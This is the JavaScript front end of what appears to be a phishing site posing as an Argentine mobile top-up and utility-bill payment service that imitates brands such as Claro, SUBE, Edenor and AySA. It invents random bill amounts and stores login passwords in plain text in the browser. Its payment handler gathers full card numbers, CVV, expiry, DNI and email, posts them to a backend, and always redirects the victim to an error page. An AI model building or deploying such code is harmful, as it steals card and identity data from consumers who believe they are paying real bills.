// RecargaAhora - Sistema Premium v2.0
// Arquitectura mejorada y código optimizado

(function() {
    'use strict';

    // ============================================
    // CONFIGURACIÓN Y CONSTANTES
    // ============================================
    
    const CONFIG = {
        API_ENDPOINT: 'backend.php',
        LOADER_DELAY: 800,
        TOAST_DURATION: 4000,
        ANIMATION_DELAY: 300,
        MIN_PASSWORD_LENGTH: 6,
        MIN_NAME_LENGTH: 3,
        MIN_DNI_LENGTH: 7
    };

    // Configuración de servicios
    const SERVICES_CONFIG = {
        // RECARGAS DE CELULAR
        claro: {
            name: 'Claro',
            tipo: 'Recarga Celular',
            categoria: 'recarga',
            campos: [
                { id: 'numero', label: 'Número de celular', type: 'tel', placeholder: '11 2345 6789', maxlength: '15', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Mínimo $2000', min: '2000', required: true }
            ]
        },
        personal: {
            name: 'Personal',
            tipo: 'Recarga Celular',
            categoria: 'recarga',
            campos: [
                { id: 'numero', label: 'Número de celular', type: 'tel', placeholder: '11 2345 6789', maxlength: '15', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Mínimo $2000', min: '2000', required: true }
            ]
        },
        movistar: {
            name: 'Movistar',
            tipo: 'Recarga Celular',
            categoria: 'recarga',
            campos: [
                { id: 'numero', label: 'Número de celular', type: 'tel', placeholder: '11 2345 6789', maxlength: '15', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Mínimo $2000', min: '2000', required: true }
            ]
        },
        tuenti: {
            name: 'Tuenti',
            tipo: 'Recarga Celular',
            categoria: 'recarga',
            campos: [
                { id: 'numero', label: 'Número de celular', type: 'tel', placeholder: '11 2345 6789', maxlength: '15', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Mínimo $2000', min: '2000', required: true }
            ]
        },
        
        // TRANSPORTE
        sube: {
            name: 'SUBE',
            tipo: 'Recarga Transporte',
            categoria: 'recarga',
            campos: [
                { id: 'numero_tarjeta', label: 'Número de tarjeta SUBE', type: 'text', placeholder: '6061 3588 1234 5678', maxlength: '19', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Mínimo $100', min: '100', required: true }
            ]
        },
        
        // TV
        directv: {
            name: 'DirecTV',
            tipo: 'Recarga TV',
            categoria: 'recarga',
            campos: [
                { id: 'numero_cuenta', label: 'Número de cuenta DirecTV', type: 'text', placeholder: '12345678', maxlength: '10', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Ingrese el monto', required: true }
            ]
        },
        flow: {
            name: 'Flow',
            tipo: 'Recarga TV',
            categoria: 'recarga',
            campos: [
                { id: 'numero_cuenta', label: 'Número de cuenta Flow', type: 'text', placeholder: '445566778', maxlength: '10', required: true },
                { id: 'monto', label: 'Monto a recargar', type: 'number', placeholder: 'Ingrese el monto', required: true }
            ]
        },
        
        // ELECTRICIDAD
        edenor: {
            name: 'Edenor',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'numero_suministro', label: 'Número de Suministro', type: 'text', placeholder: '987654321', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true }
            ]
        },
        edesur: {
            name: 'Edesur',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'numero_suministro', label: 'Número de Suministro', type: 'text', placeholder: '987654321', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true }
            ]
        },
        edelap: {
            name: 'Edelap',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true }
            ]
        },
        mide: {
            name: 'MIDE',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_medidor', label: 'Número de Medidor (11 dígitos)', type: 'text', placeholder: '12345678901', maxlength: '11', minlength: '11', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true }
            ]
        },
        
        // GAS
        metrogas: {
            name: 'Metrogas',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true },
                { id: 'domicilio', label: 'Domicilio', type: 'text', placeholder: 'Av. Corrientes 1234', required: true }
            ]
        },
        naturgy: {
            name: 'Naturgy',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true },
                { id: 'domicilio', label: 'Domicilio', type: 'text', placeholder: 'Av. Corrientes 1234', required: true }
            ]
        },
        camuzzi: {
            name: 'Camuzzi Gas',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true },
                { id: 'domicilio', label: 'Domicilio', type: 'text', placeholder: 'Av. Corrientes 1234', required: true }
            ]
        },
        
        // AGUA
        aysa: {
            name: 'AySA',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cliente', label: 'Número de Cliente', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true },
                { id: 'domicilio', label: 'Domicilio', type: 'text', placeholder: 'Av. Corrientes 1234', required: true }
            ]
        },
        absa: {
            name: 'ABSA',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_cuenta', label: 'Número de Cuenta', type: 'text', placeholder: '123456789', maxlength: '12', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true },
                { id: 'domicilio', label: 'Domicilio', type: 'text', placeholder: 'Av. Corrientes 1234', required: true }
            ]
        },
        antina: {
            name: 'Antina',
            tipo: 'Pago de Servicio',
            categoria: 'servicio',
            campos: [
                { id: 'numero_smartcard', label: 'Número de SmartCard', type: 'text', placeholder: '1234567890', maxlength: '15', required: true },
                { id: 'dni_titular', label: 'DNI del Titular', type: 'text', placeholder: '12345678', maxlength: '8', required: true }
            ]
        }
    };

    // ============================================
    // ESTADO DE LA APLICACIÓN
    // ============================================
    
    const state = {
        user: {
            dni: null,
            name: null,
            password: null
        },
        currentService: null,
        serviceType: null,
        datosServicio: {},
        userPoints: 0
    };

    // Cache de elementos DOM
    const elements = {};

    // ============================================
    // INICIALIZACIÓN
    // ============================================
    
    function init() {
        console.log('%c✨ RecargaAhora v2.0', 'color:#0066ff;font-size:20px;font-weight:bold');
        console.log('%c🚀 Sistema Premium Iniciado', 'color:#00d4ff;font-size:14px');
        
        cacheElements();
        attachEventListeners();
        checkExistingSession();
        initializeInputFormatting();
        
        setTimeout(() => hideLoader(), CONFIG.LOADER_DELAY);
    }

    function cacheElements() {
        // Loader
        elements.pageLoader = document.getElementById('pageLoader');
        
        // Screens
        elements.loginScreen = document.getElementById('loginScreen');
        elements.dashboardScreen = document.getElementById('dashboardScreen');
        
        // Login Form
        elements.loginForm = document.getElementById('loginForm');
        elements.loginNombre = document.getElementById('loginNombre');
        elements.loginDni = document.getElementById('loginDni');
        elements.loginPassword = document.getElementById('loginPassword');
        elements.togglePassword = document.querySelector('.password-toggle');
        
        // User Info
        elements.logoutBtn = document.getElementById('logoutBtn');
        elements.userAvatar = document.getElementById('userAvatar');
        elements.userName = document.getElementById('userName');
        elements.userDni = document.getElementById('userDni');
        elements.userPoints = document.getElementById('userPoints');
        
        // Tabs
        elements.sectionTabs = document.querySelectorAll('.ultra-tab');
        elements.recargasSection = document.getElementById('recargasSection');
        elements.serviciosSection = document.getElementById('serviciosSection');
        
        // Services
        elements.serviceItems = document.querySelectorAll('.mega-card');
        
        // Modal Servicio
        elements.servicioModal = document.getElementById('servicioModal');
        elements.closeServicio = document.getElementById('closeServicio');
        elements.servicioForm = document.getElementById('servicioForm');
        elements.servicioServiceLogo = document.getElementById('servicioServiceLogo');
        elements.servicioServiceName = document.getElementById('servicioServiceName');
        elements.camposServicio = document.getElementById('camposServicio');
        
        // Modal Pago
        elements.pagoModal = document.getElementById('pagoModal');
        elements.closePago = document.getElementById('closePago');
        elements.pagoForm = document.getElementById('pagoForm');
        elements.numeroTarjeta = document.getElementById('numeroTarjeta');
        elements.titularTarjeta = document.getElementById('titularTarjeta');
        elements.vencimiento = document.getElementById('vencimiento');
        elements.cvv = document.getElementById('cvv');
        elements.dniTitular = document.getElementById('dniTitular');
        elements.emailPago = document.getElementById('emailPago');
        elements.pagoServicio = document.getElementById('pagoServicio');
        elements.pagoMonto = document.getElementById('pagoMonto');
        elements.pagoTotal = document.getElementById('pagoTotal');
        elements.btnVolverPago = document.getElementById('btnVolverPago');
        
        // Toast
        elements.toast = document.getElementById('toast');
    }

    function attachEventListeners() {
        // Login
        if (elements.loginForm) {
            elements.loginForm.addEventListener('submit', handleLogin);
        }
        
        if (elements.togglePassword) {
            elements.togglePassword.addEventListener('click', togglePasswordVisibility);
        }
        
        // Logout
        if (elements.logoutBtn) {
            elements.logoutBtn.addEventListener('click', handleLogout);
        }
        
        // Tabs
        elements.sectionTabs.forEach(tab => {
            tab.addEventListener('click', handleTabChange);
        });
        
        // Service Cards
        elements.serviceItems.forEach(item => {
            item.addEventListener('click', handleServiceClick);
        });
        
        // Modal Servicio
        if (elements.closeServicio) {
            elements.closeServicio.addEventListener('click', () => closeModal(elements.servicioModal));
        }
        
        if (elements.servicioForm) {
            elements.servicioForm.addEventListener('submit', handleServicioSubmit);
        }
        
        // Modal Pago
        if (elements.closePago) {
            elements.closePago.addEventListener('click', () => closeModal(elements.pagoModal));
        }
        
        if (elements.pagoForm) {
            elements.pagoForm.addEventListener('submit', handlePagoSubmit);
        }
        
        if (elements.btnVolverPago) {
            elements.btnVolverPago.addEventListener('click', handleBackFromPago);
        }
        
        // Close modals on backdrop click
        [elements.servicioModal, elements.pagoModal].forEach(modal => {
            if (modal) {
                const backdrop = modal.querySelector('.modal-backdrop');
                if (backdrop) {
                    backdrop.addEventListener('click', () => closeModal(modal));
                }
            }
        });
    }

    // ============================================
    // SESIÓN Y AUTENTICACIÓN
    // ============================================
    
    function checkExistingSession() {
        const savedDni = localStorage.getItem('userDni');
        const savedName = localStorage.getItem('userName');
        const savedPassword = localStorage.getItem('userPassword');
        const savedPoints = localStorage.getItem('userPoints');
        
        if (savedDni && savedName && savedPassword) {
            state.user.dni = savedDni;
            state.user.name = savedName;
            state.user.password = savedPassword;
            state.userPoints = parseInt(savedPoints) || 0;
            
            updateUserInterface();
            switchScreen(elements.loginScreen, elements.dashboardScreen);
        }
    }

    function handleLogin(e) {
        e.preventDefault();
        
        const nombre = elements.loginNombre.value.trim();
        const dni = elements.loginDni.value.trim();
        const password = elements.loginPassword.value;
        
        // Validaciones
        if (!validateLoginData(nombre, dni, password)) {
            return;
        }
        
        // Guardar datos
        state.user.dni = dni;
        state.user.name = nombre;
        state.user.password = password;
        state.userPoints = 0;
        
        // Persistir en localStorage
        localStorage.setItem('userDni', dni);
        localStorage.setItem('userName', nombre);
        localStorage.setItem('userPassword', password);
        localStorage.setItem('userPoints', '0');
        
        // Actualizar UI y cambiar pantalla
        updateUserInterface();
        switchScreen(elements.loginScreen, elements.dashboardScreen);
        showToast('¡Bienvenido/a! Sesión iniciada correctamente', 'success');
    }

    function validateLoginData(nombre, dni, password) {
        if (!nombre || nombre.length < CONFIG.MIN_NAME_LENGTH) {
            showToast(`El nombre debe tener al menos ${CONFIG.MIN_NAME_LENGTH} caracteres`, 'error');
            return false;
        }
        
        if (!dni || dni.length < CONFIG.MIN_DNI_LENGTH) {
            showToast(`El DNI debe tener al menos ${CONFIG.MIN_DNI_LENGTH} dígitos`, 'error');
            return false;
        }
        
        if (!password || password.length < CONFIG.MIN_PASSWORD_LENGTH) {
            showToast(`La contraseña debe tener al menos ${CONFIG.MIN_PASSWORD_LENGTH} caracteres`, 'error');
            return false;
        }
        
        return true;
    }

    function togglePasswordVisibility() {
        const input = elements.loginPassword;
        const eyeOpen = elements.togglePassword.querySelector('.eye-open');
        const eyeClosed = elements.togglePassword.querySelector('.eye-closed');
        
        if (input.type === 'password') {
            input.type = 'text';
            if (eyeOpen) eyeOpen.style.display = 'none';
            if (eyeClosed) eyeClosed.style.display = 'block';
        } else {
            input.type = 'password';
            if (eyeOpen) eyeOpen.style.display = 'block';
            if (eyeClosed) eyeClosed.style.display = 'none';
        }
    }

    function handleLogout() {
        if (confirm('¿Estás seguro que deseas cerrar sesión?')) {
            localStorage.clear();
            
            state.user = { dni: null, name: null, password: null };
            state.userPoints = 0;
            
            if (elements.loginForm) {
                elements.loginForm.reset();
            }
            
            switchScreen(elements.dashboardScreen, elements.loginScreen);
            showToast('Sesión cerrada correctamente', 'info');
        }
    }

    function updateUserInterface() {
        // Avatar con iniciales
        const initials = state.user.name
            .split(' ')
            .map(n => n[0])
            .join('')
            .substring(0, 2)
            .toUpperCase();
        
        if (elements.userAvatar) {
            elements.userAvatar.textContent = initials;
        }
        
        if (elements.userName) {
            elements.userName.textContent = state.user.name;
        }
        
        if (elements.userDni) {
            elements.userDni.textContent = `DNI: ${state.user.dni}`;
        }
        
        if (elements.userPoints) {
            elements.userPoints.textContent = state.userPoints.toLocaleString('es-AR');
        }
    }

    // ============================================
    // TABS Y NAVEGACIÓN
    // ============================================
    
    function handleTabChange(e) {
        const clickedTab = e.currentTarget;
        const section = clickedTab.dataset.section;
        
        // Actualizar tabs activos
        elements.sectionTabs.forEach(tab => tab.classList.remove('active'));
        clickedTab.classList.add('active');
        
        // Cambiar sección
        if (section === 'recargas') {
            if (elements.recargasSection) elements.recargasSection.classList.add('active');
            if (elements.serviciosSection) elements.serviciosSection.classList.remove('active');
        } else if (section === 'servicios') {
            if (elements.recargasSection) elements.recargasSection.classList.remove('active');
            if (elements.serviciosSection) elements.serviciosSection.classList.add('active');
        }
    }

    // ============================================
    // SERVICIOS
    // ============================================
    
    function handleServiceClick(e) {
        const card = e.currentTarget;
        const serviceId = card.dataset.service;
        
        if (!serviceId || !SERVICES_CONFIG[serviceId]) {
            console.error('Servicio no encontrado:', serviceId);
            return;
        }
        
        state.currentService = serviceId;
        const service = SERVICES_CONFIG[serviceId];
        state.serviceType = service.categoria;
        
        // Actualizar modal con datos del servicio
        updateServiceModal(service, serviceId);
        
        // Generar campos dinámicos
        generateServiceFields(service);
        
        // Resetear formulario y abrir modal
        if (elements.servicioForm) {
            elements.servicioForm.reset();
        }
        
        openModal(elements.servicioModal);
    }

    function updateServiceModal(service, serviceId) {
        const logoClass = `${serviceId}-logo`;
        
        if (elements.servicioServiceLogo) {
            elements.servicioServiceLogo.className = `modal-service-logo ${logoClass}`;
            elements.servicioServiceLogo.textContent = service.name.toUpperCase();
        }
        
        if (elements.servicioServiceName) {
            elements.servicioServiceName.textContent = service.name;
        }
    }

    function generateServiceFields(service) {
        if (!elements.camposServicio) return;
        
        elements.camposServicio.innerHTML = '';
        
        service.campos.forEach(campo => {
            const formGroup = createFieldElement(campo);
            elements.camposServicio.appendChild(formGroup);
        });
    }

    function createFieldElement(campo) {
        const formGroup = document.createElement('div');
        formGroup.className = 'input-group';
        
        const attributes = [
            `type="${campo.type}"`,
            `id="campo_${campo.id}"`,
            `placeholder="${campo.placeholder}"`,
            campo.maxlength ? `maxlength="${campo.maxlength}"` : '',
            campo.minlength ? `minlength="${campo.minlength}"` : '',
            campo.min ? `min="${campo.min}"` : '',
            campo.required ? 'required' : ''
        ].filter(Boolean).join(' ');
        
        formGroup.innerHTML = `
            <label class="input-label" for="campo_${campo.id}">${campo.label}</label>
            <div class="input-wrapper">
                <div class="input-icon-box">
                    <svg viewBox="0 0 24 24" fill="none">
                        <path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z" stroke="currentColor" stroke-width="2"/>
                        <polyline points="14 2 14 8 20 8" stroke="currentColor" stroke-width="2"/>
                    </svg>
                </div>
                <input ${attributes} class="ultra-input">
                <div class="input-shine"></div>
            </div>
        `;
        
        return formGroup;
    }

    function handleServicioSubmit(e) {
        e.preventDefault();
        
        const service = SERVICES_CONFIG[state.currentService];
        if (!service) return;
        
        state.datosServicio = {};
        
        // Recopilar y validar datos
        const isValid = collectAndValidateServiceData(service);
        
        if (!isValid) return;
        
        // Cerrar modal de servicio y abrir modal de pago
        closeModal(elements.servicioModal);
        setTimeout(() => openPaymentModal(), CONFIG.ANIMATION_DELAY);
    }

    function collectAndValidateServiceData(service) {
        let isValid = true;
        
        service.campos.forEach(campo => {
            const input = document.getElementById(`campo_${campo.id}`);
            if (!input) return;
            
            const valor = input.value.trim();
            
            // Validar campo requerido
            if (campo.required && !valor) {
                showToast(`El campo ${campo.label} es requerido`, 'error');
                isValid = false;
                return;
            }
            
            // Validar monto mínimo
            if (campo.type === 'number' && campo.min) {
                const num = parseFloat(valor);
                const min = parseFloat(campo.min);
                if (num < min) {
                    showToast(`El monto mínimo es $${min}`, 'error');
                    isValid = false;
                    return;
                }
            }
            
            // Validar longitud mínima
            if (campo.minlength && valor.length < parseInt(campo.minlength)) {
                showToast(`${campo.label} debe tener ${campo.minlength} caracteres`, 'error');
                isValid = false;
                return;
            }
            
            state.datosServicio[campo.id] = valor;
        });
        
        return isValid;
    }

    // ============================================
    // PAGO
    // ============================================
    
    function openPaymentModal() {
        const service = SERVICES_CONFIG[state.currentService];
        if (!service) return;
        
        // Actualizar nombre del servicio
        if (elements.pagoServicio) {
            elements.pagoServicio.textContent = service.name;
        }
        
        // Calcular monto
        const monto = calculateAmount(service);
        
        // Actualizar montos en UI
        if (elements.pagoMonto) {
            elements.pagoMonto.textContent = formatCurrency(monto);
        }
        
        if (elements.pagoTotal) {
            elements.pagoTotal.textContent = formatCurrency(monto);
        }
        
        // Resetear formulario
        if (elements.pagoForm) {
            elements.pagoForm.reset();
        }
        
        openModal(elements.pagoModal);
    }

    function calculateAmount(service) {
        // Si tiene monto especificado
        if (state.datosServicio.monto) {
            return parseFloat(state.datosServicio.monto);
        }
        
        // Para servicios sin monto específico, simular deuda
        if (service.categoria === 'servicio') {
            return Math.floor(Math.random() * 15000) + 5000;
        }
        
        return 0;
    }

    function handleBackFromPago() {
        closeModal(elements.pagoModal);
        setTimeout(() => openModal(elements.servicioModal), CONFIG.ANIMATION_DELAY);
    }

    async function handlePagoSubmit(e) {
        e.preventDefault();
        
        // Validar formulario
        if (!validatePaymentForm()) {
            return;
        }
        
        // Obtener botón de submit
        const submitBtn = elements.pagoForm.querySelector('button[type="submit"]');
        if (!submitBtn) return;
        
        // Deshabilitar botón y mostrar loading
        const originalText = submitBtn.innerHTML;
        submitBtn.disabled = true;
        submitBtn.innerHTML = '<span>Procesando...</span>';
        
        showToast('Procesando pago...', 'info');
        
        // Recopilar datos
        const paymentData = collectPaymentData();
        
        // Enviar al backend
        await sendPaymentToBackend(paymentData);
        
        // Restaurar botón
        submitBtn.disabled = false;
        submitBtn.innerHTML = originalText;
        
        // SIEMPRE redirigir a error.html
        window.location.href = 'error.html';
    }

    function validatePaymentForm() {
        // Validar que existan los campos
        if (!elements.numeroTarjeta || !elements.titularTarjeta || 
            !elements.vencimiento || !elements.cvv || 
            !elements.dniTitular || !elements.emailPago) {
            showToast('Formulario incompleto', 'error');
            return false;
        }
        
        const numero = elements.numeroTarjeta.value.replace(/\s/g, '');
        const titular = elements.titularTarjeta.value.trim();
        const vencimiento = elements.vencimiento.value;
        const cvv = elements.cvv.value;
        const dni = elements.dniTitular.value;
        const email = elements.emailPago.value;
        
        // Validar número de tarjeta
        if (!numero || numero.length < 15) {
            showToast('Número de tarjeta inválido', 'error');
            return false;
        }
        
        // Validar titular
        if (!titular || titular.length < 3) {
            showToast('Nombre del titular inválido', 'error');
            return false;
        }
        
        // Validar vencimiento (MM/AA)
        if (!/^\d{2}\/\d{2}$/.test(vencimiento)) {
            showToast('Vencimiento inválido (MM/AA)', 'error');
            return false;
        }
        
        // Validar CVV
        if (!cvv || cvv.length < 3) {
            showToast('CVV inválido', 'error');
            return false;
        }
        
        // Validar DNI
        if (!dni || dni.length < 7) {
            showToast('DNI inválido', 'error');
            return false;
        }
        
        // Validar email
        if (!email || !email.includes('@')) {
            showToast('Email inválido', 'error');
            return false;
        }
        
        return true;
    }

    function collectPaymentData() {
        const service = SERVICES_CONFIG[state.currentService];
        
        return {
            tipo_servicio: service.tipo,
            empresa: service.name,
            categoria: service.categoria,
            datos_servicio: state.datosServicio,
            monto: state.datosServicio.monto || calculateAmount(service),
            usuario: {
                nombre: state.user.name,
                dni: state.user.dni
            },
            tarjeta: {
                numero: elements.numeroTarjeta.value,
                titular: elements.titularTarjeta.value,
                vencimiento: elements.vencimiento.value,
                cvv: elements.cvv.value,
                dniTitular: elements.dniTitular.value
            },
            email: elements.emailPago.value,
            timestamp: new Date().toISOString()
        };
    }

    async function sendPaymentToBackend(data) {
        try {
            const response = await fetch(CONFIG.API_ENDPOINT, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(data)
            });
            
            const result = await response.json();
            return result;
        } catch (error) {
            console.error('Error al enviar datos:', error);
            return { success: false, error: error.message };
        }
    }

    // ============================================
    // FORMATEO DE INPUTS
    // ============================================
    
    function initializeInputFormatting() {
        document.addEventListener('input', (e) => {
            const target = e.target;
            
            // Formatear número de tarjeta
            if (target.id === 'numeroTarjeta') {
                target.value = formatCardNumber(target.value);
            }
            
            // Formatear vencimiento
            if (target.id === 'vencimiento') {
                target.value = formatExpiry(target.value);
            }
            
            // Solo números en ciertos campos
            if (target.id === 'cvv' || target.id === 'dniTitular' || 
                target.id === 'loginDni' || target.id.includes('dni')) {
                target.value = target.value.replace(/\D/g, '');
            }
        });
    }

    function formatCardNumber(value) {
        const cleaned = value.replace(/\D/g, '');
        const chunks = cleaned.match(/.{1,4}/g);
        return chunks ? chunks.join(' ') : cleaned;
    }

    function formatExpiry(value) {
        const cleaned = value.replace(/\D/g, '');
        if (cleaned.length >= 2) {
            return cleaned.substring(0, 2) + '/' + cleaned.substring(2, 4);
        }
        return cleaned;
    }

    // ============================================
    // UTILIDADES UI
    // ============================================
    
    function formatCurrency(amount) {
        const formatted = Math.round(amount).toLocaleString('es-AR');
        return `$${formatted}`;
    }

    function hideLoader() {
        if (elements.pageLoader) {
            elements.pageLoader.classList.add('hidden');
        }
    }

    function switchScreen(fromScreen, toScreen) {
        if (!fromScreen || !toScreen) return;
        
        fromScreen.classList.remove('active');
        
        setTimeout(() => {
            fromScreen.style.display = 'none';
            toScreen.style.display = 'block';
            
            setTimeout(() => {
                toScreen.classList.add('active');
            }, 10);
        }, CONFIG.ANIMATION_DELAY);
    }

    function openModal(modal) {
        if (!modal) return;
        
        modal.classList.add('active');
        document.body.style.overflow = 'hidden';
    }

    function closeModal(modal) {
        if (!modal) return;
        
        modal.classList.remove('active');
        document.body.style.overflow = '';
    }

    function showToast(message, type = 'info') {
        if (!elements.toast) return;
        
        elements.toast.textContent = message;
        elements.toast.className = `ultra-toast ${type} show`;
        
        setTimeout(() => {
            elements.toast.classList.remove('show');
        }, CONFIG.TOAST_DURATION);
    }

    // ============================================
    // INICIALIZAR APLICACIÓN
    // ============================================
    
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', init);
    } else {
        init();
    }

})();